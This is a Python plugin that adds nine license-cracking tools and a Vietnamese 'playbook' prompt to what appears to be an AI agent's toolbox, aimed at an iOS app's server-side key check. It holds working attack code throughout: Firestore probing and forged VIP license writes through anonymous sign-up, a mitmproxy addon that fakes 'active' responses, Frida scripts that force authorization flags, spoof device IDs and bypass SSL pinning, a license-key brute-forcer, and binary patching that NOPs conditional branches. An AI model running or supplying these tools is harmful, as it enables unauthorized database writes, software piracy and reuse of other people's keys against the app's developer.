# xai_tools.py — playbook 5 lớp của X.AI: Firestore recon/write, MITM addon,
# Frida @Published + deviceID, brute key format, patch UI gate, replay.
from __future__ import annotations
import asyncio, base64, json, os, re, shutil, time
from pathlib import Path
from typing import Any, Dict, List

import requests

_BOT_NS: Dict[str, Any] = {}

EXTRA_SPECS: List[Dict[str, Any]] = [
    {"name": "firestore_recon",
     "description": "SignUp ẩn danh + list các collection license + đọc schema + test rules không cần auth.",
     "args": {"api_key": "string", "project_id": "string",
              "collections": "string=licenses,licenseKeys,keys,activations,vip,devices,menuCodes,users"}},
    {"name": "firestore_write_license",
     "description": "PATCH license VIP vào document Firestore với schema app đọc (status/expiresAt/deviceID/code/message).",
     "args": {"api_key": "string", "project_id": "string",
              "collection": "string=licenses", "key": "string",
              "device_id": "string=null", "code": "string=BEU-VIP-MOCK-0001",
              "expires_at": "int=2112493681"}},
    {"name": "mitm_addon_gen",
     "description": "Sinh addon.py cho mitmproxy: trả status=active cho /license/* và /v1/accounts:signUp|/v1/token.",
     "args": {"port": "int=8443"}},
    {"name": "frida_swiftui_published",
     "description": "Sinh script Frida ép @Published isAuthorized + hook statusSnapshot + log activate/URLSession.",
     "args": {"module_name": "string=beu",
              "offsets": "object|null"}},
    {"name": "frida_device_id_hook",
     "description": "Sinh script Frida hook identifierForVendor + log device id + fake nếu cần.",
     "args": {"fake_uuid": "string|null"}},
    {"name": "key_format_bruteforce",
     "description": "Sinh script brute-force format key (VD VIP-<năm>-<3 số>-<4 ký tự>) có rate-limit.",
     "args": {"api": "string", "year": "int=2026", "start": "int=1",
              "end": "int=999", "suffix_chars": "string=ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789",
              "suffix_len": "int=4", "delay": "float=2.0",
              "not_found_marker": "string=không tồn tại"}},
    {"name": "gate_patch_ui",
     "description": "Tìm nhánh điều kiện (cbz/tbz/b.eq) gần địa chỉ gọi LicenseGateView và đề xuất patch (b content / nop).",
     "args": {"path": "string", "offset": "int", "size": "int=512",
              "arch": "string=arm64", "apply": "bool=false"}},
    {"name": "mitm_replay_helper",
     "description": "Hướng dẫn + sinh curl replay từ flow mitmproxy (idToken còn hạn, deviceID gốc).",
     "args": {"url": "string", "method": "string=POST", "body": "object|null",
              "token": "string|null", "device_id": "string|null"}},
    {"name": "ssl_pin_bypass_script",
     "description": "Sinh script Frida bypass SSL pinning (SecTrustEvaluate + SSL_set_session + SecTrustEvaluateWithError).",
     "args": {}},
]

XAI_PROMPT = """

[XAI PLAYBOOK — 5 LỚP SERVER-SIDE]
Khi app kiểm tra key qua server, đánh đúng tầng — sai tầng là mất thời gian:
L1 UI Gate (LicenseGateView, SwiftUI): patch/hook state LicenseManager.isAuthorized. Nếu gate ở BeuApp.body đọc $isAuthorized (Combine @Published) hoặc @State chứ không gọi getter mỗi lần render → phải ép giá trị lưu (Published<Bool>), không chỉ ép getter.
L2 LicenseManager.activate(key:): POST /license/activate → giả lập response, hook, hoặc patch so sánh status.
L3 Server REST (Firestore + proxy): firestore_recon để xem rules có hở không; nếu hở → firestore_write_license ghi document với đúng field app đọc (status=active, expiresAt tương lai, deviceID, code, message).
L4 Firebase Auth ẩn danh (/v1/accounts:signUp?key=): dùng signUp → idToken → dùng idToken gọi Firestore.
L5 deviceID binding + menu-code: frida_device_id_hook (identifierForVendor), patch so sánh local (gate_patch_ui), hoặc MITM/mock /license/menu-code (mitm_addon_gen).

CÔNG CỤ ĐẶC BIỆT:
- firestore_recon: signUp + list collection + đọc schema + test rules không auth.
- firestore_write_license: PATCH document với schema app đọc.
- mitm_addon_gen: sinh addon.py cho mitmproxy để giả trạng thái active cho mọi request.
- frida_swiftui_published: ép @Published + statusSnapshot.
- frida_device_id_hook: fake identifierForVendor.
- key_format_bruteforce: brute format key (chỉ khi entropy thấp).
- gate_patch_ui: tìm cbz/tbz quanh BeuApp.body → patch b content hoặc nop.
- mitm_replay_helper: replay flow mitmproxy.
- ssl_pin_bypass_script: bypass SSL pinning.

THỨ TỰ THỰC CHIẾN:
1) curl/list Firestore → nếu rules hở: đọc schema + ghi license (nhanh nhất).
2) Rules kín → MITM 5 phút lấy JSON chuẩn rồi dựng mock (mitm_addon_gen / gen_mock_server).
3) Vướng UI → hook statusSnapshot + init flag (frida_swiftui_published).
4) Có key người khác nhưng lệch máy → patch deviceID (frida_device_id_hook).
"""


def _esc(s: str) -> str:
    tokens = ("{mode_hint}", "{max_steps}", "{catalog}")
    for t in tokens:
        s = s.replace(t, f"\x00{t[1:-1]}\x00")
    s = s.replace("{", "{{").replace("}", "}}")
    for t in tokens:
        s = s.replace(f"\x00{t[1:-1]}\x00", t)
    return s


def build_prompt_suffix(uses_format: bool) -> str:
    return _esc(XAI_PROMPT) if uses_format else XAI_PROMPT


def _user_dir(uid: int) -> Path:
    return _BOT_NS["user_dir"](uid)


def _auth_signup(api_key: str) -> tuple[dict, str]:
    r = requests.post(
        f"https://identitytoolkit.googleapis.com/v1/accounts:signUp?key={api_key}",
        json={"returnSecureToken": True}, timeout=15,
    )
    data = r.json()
    if "idToken" not in data:
        raise RuntimeError(f"signUp fail: {data}")
    return data, data["idToken"]


# ── 1. firestore_recon ──────────────────────────────────────────────────────
def _h_firestore_recon(self, args: Dict[str, Any]) -> str:
    api_key = str(args.get("api_key") or "").strip()
    project = str(args.get("project_id") or "").strip()
    if not api_key or not project:
        return "❌ cần api_key + project_id"
    cols = [c.strip() for c in str(args.get("collections") or
            "licenses,licenseKeys,keys,activations,vip,devices,menuCodes,users").split(",") if c.strip()]
    base = f"https://firestore.googleapis.com/v1/projects/{project}/databases/(default)/documents"
    lines = [f"🔥 firestore_recon · project={project}"]

    # test rules KHÔNG auth
    lines.append("\n[test read unauth]")
    for c in cols[:4]:
        try:
            r = requests.get(f"{base}/{c}?key={api_key}&pageSize=1", timeout=10)
            lines.append(f"  {c}: HTTP {r.status_code} · {r.text[:120].replace(chr(10),' ')}")
        except Exception as e:
            lines.append(f"  {c}: lỗi {e}")

    # signUp
    try:
        auth, token = _auth_signup(api_key)
    except Exception as e:
        lines.append(f"\n❌ signUp: {e}")
        return "\n".join(lines)
    uid = auth.get("localId", "")
    lines.append(f"\n[auth] uid={uid}")
    headers = {"Authorization": f"Bearer {token}"}

    # list + schema
    lines.append("\n[list có auth]")
    for c in cols:
        try:
            r = requests.get(f"{base}/{c}?key={api_key}&pageSize=5", headers=headers, timeout=12)
            if r.status_code == 200:
                docs = r.json().get("documents") or []
                lines.append(f"  {c}: HTTP 200 · {len(docs)} docs")
                if docs:
                    fields = docs[0].get("fields", {})
                    lines.append(f"    sample id: {docs[0].get('name','').split('/')[-1]}")
                    lines.append(f"    schema: {json.dumps(fields, ensure_ascii=False)[:220]}")
            else:
                lines.append(f"  {c}: HTTP {r.status_code} · {r.text[:100].replace(chr(10),' ')}")
        except Exception as e:
            lines.append(f"  {c}: lỗi {e}")
    return "\n".join(lines)


# ── 2. firestore_write_license ──────────────────────────────────────────────
def _h_firestore_write_license(self, args: Dict[str, Any]) -> str:
    api_key = str(args.get("api_key") or "").strip()
    project = str(args.get("project_id") or "").strip()
    key = str(args.get("key") or "").strip()
    col = str(args.get("collection") or "licenses").strip()
    if not api_key or not project or not key:
        return "❌ cần api_key + project_id + key (document id)"
    device_id = args.get("device_id")
    code = str(args.get("code") or "BEU-VIP-MOCK-0001")
    exp = int(args.get("expires_at") or 2112493681)

    try:
        auth, token = _auth_signup(api_key)
        device_id = device_id or auth.get("localId") or ""
    except Exception as e:
        return f"❌ signUp: {e}"

    base = f"https://firestore.googleapis.com/v1/projects/{project}/databases/(default)/documents"
    payload = {"fields": {
        "status": {"stringValue": "active"},
        "expiresAt": {"integerValue": str(exp)},
        "deviceID": {"stringValue": str(device_id)},
        "code": {"stringValue": code},
        "message": {"stringValue": "ok"},
    }}
    headers = {"Authorization": f"Bearer {token}", "Content-Type": "application/json"}

    for c in (col, "licenses", "users", "activations", "vip"):
        try:
            r = requests.patch(f"{base}/{c}/{key}?key={api_key}",
                               headers=headers, json=payload, timeout=15)
            if r.status_code == 200:
                return (f"✅ PATCH OK `{c}/{key}` · deviceID={device_id}\n"
                        f"   expiresAt={exp}")
            if r.status_code == 403:
                print(f"[403] {c}")
                continue
            print(f"[{r.status_code}] {c}: {r.text[:80]}")
        except Exception as e:
            print(f"[err] {c}: {e}")
    return f"❌ Không collection nào ghi được (rules kín). Thử MITM thay thế."


# ── 3. mitm_addon_gen ───────────────────────────────────────────────────────
MITM_ADDON = '''# V89 XAI — mitmproxy addon giả trạng thái active
# chạy: mitmproxy -s addon.py --listen-port 8443
from mitmproxy import http
import json, time

FUTURE = int(time.time()) + 3600 * 24 * 3650

def response(flow: http.HTTPFlow):
    p = flow.request.path
    body = {"status": "active", "expiresAt": FUTURE,
            "code": "BEU-VIP-MOCK-0001", "message": "ok"}
    if "/v1/accounts:signUp" in p or "/v1/token" in p:
        body = {"idToken": "mock-id", "refreshToken": "mock-rt",
                "expiresIn": "3600", "localId": "mock-uid"}
    elif "/license/activate" in p or "/license/menu-code" in p:
        pass
    else:
        return
    flow.response = http.Response.make(
        200, json.dumps(body).encode(), {"Content-Type": "application/json"})
'''


def _h_mitm_addon_gen(self, args: Dict[str, Any]) -> str:
    port = int(args.get("port") or 8443)
    path = _user_dir(self.user_id) / "mitm_addon.py"
    path.write_text(MITM_ADDON, "utf-8")
    return (f"✅ {path}\n"
            f"Chạy: mitmproxy -s {path.name} --listen-port {port}\n"
            "Sau đó trên máy: WiFi → HTTP Proxy → IP:port + cài CA mitmproxy, "
            "hoặc /etc/hosts trỏ domain app về IP máy chạy mitmproxy.")


# ── 4. frida_swiftui_published ──────────────────────────────────────────────
FRIDA_PUBLISHED = r"""// V89 XAI — ép @Published isAuthorized + statusSnapshot + log activate
// frida -U -f <bundle> -l swiftui_published.js --no-pause
const NAME = "%(module_name)s";
const OFF = %(offsets)s;

const base = Process.getModuleByName(NAME).base;

// Ép getter
if (OFF.getterTm) {
  Interceptor.replace(base.add(OFF.getterTm), new NativeCallback(() => 1, 'bool', []));
  console.log('[+] replaced getterTm @', OFF.getterTm.toString(16));
}

// Ép Published<Bool>
function forcePublished(objPtr) {
  try { objPtr.add(0x0).writeU8(1); } catch (e) {}
}

// Hook statusSnapshot: sau khi chạy xong ghi byte 1 lên x0
if (OFF.status) {
  Interceptor.attach(base.add(OFF.status), {
    onEnter(args) { this.x0 = args[0]; },
    onLeave(ret) { forcePublished(this.x0); }
  });
}

// Log activate
if (OFF.activate) {
  Interceptor.attach(base.add(OFF.activate), {
    onEnter(args) {
      try { console.log('[activate] ' + new ObjC.Object(args[0]).toString()); } catch (e) {}
    }
  });
}

// Log URLSession
const NSURLSession = ObjC.classes.NSURLSession;
Interceptor.attach(NSURLSession['- dataTaskWithRequest:completionHandler:'].implementation, {
  onEnter(args) {
    const req = new ObjC.Object(args[2]);
    console.log('[req] ' + req.URL().absoluteString());
  }
});
"""


def _h_frida_swiftui_published(self, args: Dict[str, Any]) -> str:
    module_name = str(args.get("module_name") or "beu")
    offs = args.get("offsets") or {
        "getter": "0x0ad3b4",
        "getterTm": "0x0b2b9c",
        "activate": "0x0b589c",
        "status": "0x0b6570",
        "menuCode": "0x0ad9a4",
    }
    code = FRIDA_PUBLISHED % {
        "module_name": module_name,
        "offsets": json.dumps(offs),
    }
    path = _user_dir(self.user_id) / f"swiftui_published_{int(time.time())}.js"
    path.write_text(code, "utf-8")
    return f"✅ {path}\n```\n{code[:1400]}\n```"


# ── 5. frida_device_id_hook ─────────────────────────────────────────────────
FRIDA_DEVID = r"""// V89 XAI — hook identifierForVendor + log device id
if (ObjC.available) {
  try {
    const UIDevice = ObjC.classes.UIDevice;
    Interceptor.attach(UIDevice['- identifierForVendor'].implementation, {
      onLeave(ret) {
        try {
          console.log('[idfv] ' + new ObjC.Object(ret).UUIDString());
        } catch (e) {}
      }
    });
  } catch (e) { console.log(e); }
}
"""


def _h_frida_device_id_hook(self, args: Dict[str, Any]) -> str:
    code = FRIDA_DEVID
    fake_uuid = args.get("fake_uuid")
    if fake_uuid:
        code += f"""
// Fake UUID
if (ObjC.available) {{
  try {{
    const UIDevice = ObjC.classes.UIDevice;
    Interceptor.attach(UIDevice['- identifierForVendor'].implementation, {{
      onLeave(ret) {{ try {{ ret.replace(ObjC.classes.NSUUID.UUID().retain()); }} catch (e) {{}} }}
    }});
  }} catch (e) {{}}
}}
"""
    path = _user_dir(self.user_id) / f"device_id_hook_{int(time.time())}.js"
    path.write_text(code, "utf-8")
    return f"✅ {path}\n```\n{code[:1200]}\n```"


# ── 6. key_format_bruteforce ────────────────────────────────────────────────
BRUTE_SCRIPT = '''#!/usr/bin/env python3
"""V89 XAI — brute key format (rate-limit). Chỉ dùng khi format key đơn giản."""
import itertools, json, random, string, sys, time
import requests

API = %(api)r
YEAR = %(year)d
START = %(start)d
END = %(end)d
SUF = %(suffix_chars)r
SUF_LEN = %(suffix_len)d
DELAY = %(delay)r
NOT_FOUND = %(not_found)r

def main():
    hits = 0
    for n in range(START, END + 1):
        for combo in itertools.product(SUF, repeat=SUF_LEN):
            key = f"VIP-{YEAR}-{n:03d}-{''.join(combo)}"
            try:
                r = requests.post(API, json={"key": key, "deviceID": "probe"}, timeout=10)
                if NOT_FOUND not in r.text.lower():
                    print("HIT", key, r.status_code, r.text[:200], flush=True)
                    hits += 1
            except Exception as e:
                print("err", key, e, flush=True)
            time.sleep(DELAY + random.random() * 0.5)
            if hits >= 3:
                return
    print("done, hits =", hits)

if __name__ == "__main__":
    main()
'''


def _h_key_format_bruteforce(self, args: Dict[str, Any]) -> str:
    api = str(args.get("api") or "").strip()
    if not api:
        return "❌ cần api url (VD https://.../license/activate)"
    code = BRUTE_SCRIPT % {
        "api": api,
        "year": int(args.get("year") or 2026),
        "start": int(args.get("start") or 1),
        "end": int(args.get("end") or 999),
        "suffix_chars": str(args.get("suffix_chars") or "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"),
        "suffix_len": int(args.get("suffix_len") or 4),
        "delay": float(args.get("delay") or 2.0),
        "not_found": str(args.get("not_found_marker") or "không tồn tại"),
    }
    path = _user_dir(self.user_id) / f"brute_keys_{int(time.time())}.py"
    path.write_text(code, "utf-8")
    return f"✅ {path}\nChạy: python3 {path.name} (sẽ in HIT khi gặp key khác 'không tồn tại')\n```\n{code[:900]}\n```"


# ── 7. gate_patch_ui ────────────────────────────────────────────────────────
def _h_gate_patch_ui(self, args: Dict[str, Any]) -> str:
    try:
        import capstone  # type: ignore
    except Exception:
        return "❌ cần capstone"
    path = Path(str(args.get("path") or ""))
    if not path.exists():
        return f"❌ không thấy: {path}"
    offset = int(args.get("offset") or 0)
    size = int(args.get("size") or 512)
    arch = str(args.get("arch") or "arm64").lower()
    apply_ = bool(args.get("apply"))
    data = path.read_bytes()
    chunk = data[offset: offset + size]
    if arch == "arm64":
        md = capstone.Cs(capstone.CS_ARCH_ARM64, capstone.CS_MODE_ARM)
        cond = ("b.eq","b.ne","b.cs","b.hs","b.cc","b.lo","b.mi","b.pl","b.vs","b.vc",
                "b.hi","b.ls","b.ge","b.lt","b.gt","b.le","cbz","cbnz","tbz","tbnz")
        nop = bytes.fromhex("1f2003d5")
    elif arch in ("x64","x86_64"):
        md = capstone.Cs(capstone.CS_ARCH_X86, capstone.CS_MODE_64)
        cond = ("je","jne","jz","jnz","jg","jl","jge","jle","ja","jb","jae","jbe",
                "js","jns","jo","jno","jp","jnp")
        nop = b"\x90"
    else:
        return "❌ arch chỉ hỗ trợ arm64/x64"

    lines = [f"🔬 gate_patch_ui {path.name} offset={offset:#x} size={size} arch={arch}"]
    hits = []
    for ins in md.disasm(chunk, offset):
        if ins.mnemonic in cond:
            hits.append(ins)
            lines.append(
                f"  {ins.address:#x}: {ins.bytes.hex():<10} {ins.mnemonic:<6} {ins.op_str:<20} "
                f"nop={nop.hex()}"
            )
    if not hits:
        lines.append("  (không thấy nhánh điều kiện)")
        return "\n".join(lines)

    if apply_:
        buf = bytearray(data)
        for ins in hits:
            buf[ins.address: ins.address + len(nop)] = nop
        path.write_bytes(bytes(buf))
        lines.append(f"✅ Đã NOP {len(hits)} nhánh vào {path.name}")
    else:
        lines.append("ℹ️ Chưa apply. Truyền apply=true để ghi.")
    return "\n".join(lines)


# ── 8. mitm_replay_helper ───────────────────────────────────────────────────
def _h_mitm_replay_helper(self, args: Dict[str, Any]) -> str:
    url = str(args.get("url") or "").strip()
    if not url:
        return "❌ cần url"
    method = str(args.get("method") or "POST").upper()
    body = args.get("body") or {"key": "VIP-2026-001-AB12", "deviceID": "REPLACE_ME"}
    if isinstance(body, str):
        try: body = json.loads(body)
        except Exception: body = {"raw": body}
    token = args.get("token")
    device_id = args.get("device_id")
    if device_id:
        body["deviceID"] = device_id
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    curl = f"curl -X {method} '{url}' " + \
           " ".join(f"-H '{k}: {v}'" for k, v in headers.items()) + \
           f" -d '{json.dumps(body, ensure_ascii=False)}'"
    return (
        f"📜 Lệnh replay:\n{curl}\n\n"
        "Quy trình: mitmproxy capture → copy flow.response → sửa thành status=active → "
        "dùng curl trên để verify server trả gì, hoặc dùng mitm_addon_gen để fake runtime."
    )


# ── 9. ssl_pin_bypass_script ────────────────────────────────────────────────
FRIDA_SSL = r"""// V89 XAI — SSL pinning bypass (iOS)
if (ObjC.available) {
  try {
    const S = Module.findExportByName('Security', 'SecTrustEvaluate');
    if (S) Interceptor.replace(S, new NativeCallback(function (trust, result) {
      result.writeS32(1); return 0;
    }, 'int', ['pointer', 'pointer']));
    const S2 = Module.findExportByName('Security', 'SecTrustEvaluateWithError');
    if (S2) Interceptor.replace(S2, new NativeCallback(function () { return 1; }, 'bool', ['pointer','pointer']));
  } catch (e) {}
  try {
    const SSL = Module.findExportByName('libboringssl.dylib', 'SSL_set_session')
             || Module.findExportByName(null, 'SSL_CTX_set_verify');
    if (SSL) Interceptor.attach(SSL, { onLeave() {} });
  } catch (e) {}
  try {
    const NSURLSession = ObjC.classes.NSURLSession;
    const h = NSURLSession['- URLSession:didReceiveChallenge:completionHandler:'];
    if (h) Interceptor.attach(h.implementation, {
      onEnter(args) {
        const cb = new ObjC.Block(args[4]);
        const cred = ObjC.classes.NSURLCredential.credentialForTrust_(args[3]);
        cb.implementation(1, cred);
      }
    });
  } catch (e) {}
}
"""


def _h_ssl_pin_bypass_script(self, args: Dict[str, Any]) -> str:
    path = _user_dir(self.user_id) / f"ssl_pin_bypass_{int(time.time())}.js"
    path.write_text(FRIDA_SSL, "utf-8")
    return f"✅ {path}\n```\n{FRIDA_SSL[:900]}\n```"


HANDLERS = {
    "firestore_recon": _h_firestore_recon,
    "firestore_write_license": _h_firestore_write_license,
    "mitm_addon_gen": _h_mitm_addon_gen,
    "frida_swiftui_published": _h_frida_swiftui_published,
    "frida_device_id_hook": _h_frida_device_id_hook,
    "key_format_bruteforce": _h_key_format_bruteforce,
    "gate_patch_ui": _h_gate_patch_ui,
    "mitm_replay_helper": _h_mitm_replay_helper,
    "ssl_pin_bypass_script": _h_ssl_pin_bypass_script,
}


def register(ns: Dict[str, Any]) -> None:
    """Gắn 9 tool vào ToolBox41 + TOOL_SPECS."""
    global _BOT_NS
    _BOT_NS = ns
    specs = ns.get("TOOL_SPECS")
    box_cls = ns.get("ToolBox41")
    if not isinstance(specs, list) or box_cls is None:
        print("[xai_tools] không thấy TOOL_SPECS / ToolBox41 — bỏ qua")
        return
    have = {s.get("name") for s in specs if isinstance(s, dict)}
    for s in EXTRA_SPECS:
        if s["name"] not in have:
            specs.append(s)
    orig_init = box_cls.__init__
    def patched_init(self, *a, **kw):
        orig_init(self, *a, **kw)
        for name, fn in HANDLERS.items():
            if name not in self.handlers:
                self.handlers[name] = fn.__get__(self, box_cls)
    box_cls.__init__ = patched_init
    print(f"[xai_tools] đã gắn {len(EXTRA_SPECS)} tool vào ToolBox41")
